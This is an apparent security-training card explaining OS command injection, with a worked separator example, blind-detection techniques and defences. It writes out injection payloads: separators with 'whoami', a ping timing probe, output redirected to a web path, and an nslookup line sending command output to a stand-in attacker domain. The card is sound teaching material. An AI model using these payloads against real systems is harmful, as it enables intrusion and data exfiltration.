---
title: "Command Injection (OS Shell Injection)"
symbol: "Ci"
category: "Injection"
readTime: 3
tldr: "Untrusted input is passed to a system shell, letting command separators execute extra OS commands."
red: "Append separators like ;, &, &&, ||, backticks, or $() to confirm execution with whoami, id, or blind timing/OAST probes."
blue: "Avoid invoking a shell by passing arguments safely as an array and validating input strictly."
next: "access-control"
---

### What is Command Injection?
Command Injection (also known as Shell Injection) occurs when an application builds an operating system command by appending user input directly into a shell string. Instead of running only the intended program, the shell interprets command separators inside the input and executes additional commands as the web server user.

### Why it works
Consider an application that builds a command such as:
```bash
stockreport.pl 381 29
```
If the attacker submits `381; whoami`, the final command becomes:
```bash
stockreport.pl 381; whoami 29
```
The original command runs first, and then the injected command executes and returns its output. Common command separators include `;`, `&`, `&&`, and `||`, while Unix-based systems also support newline (`0x0a` / `\n`), backticks (`` `command` ``), and `$()` command substitution. Harmless confirmation checks include `; echo test`, `; whoami`, `; id`, and `; uname -a`.

### Blind OS Command Injection
Often the application does not return command output in the HTTP response. In blind cases, three techniques verify injection:
1. **Time delays**: Using `ping` packet counts (such as `& ping -c 10 127.0.0.1 &`) to create a measurable response delay.
2. **Redirecting output**: Writing output into a web-accessible static path (`& whoami > /var/www/static/output.txt`) and fetching that file in the browser.
3. **Out-of-band (OAST)**: Triggering a DNS or HTTP lookup to an attacker-controlled server (`& nslookup $(whoami).web-attacker.example &`).

### How to defend against it
1. **Skip the shell**: Pass arguments directly as a parameterized array to safe OS APIs instead of invoking `/bin/sh -c`.
2. **Strict allowlist validation**: Allow only expected characters (such as digits and dots for IP addresses or numeric IDs).
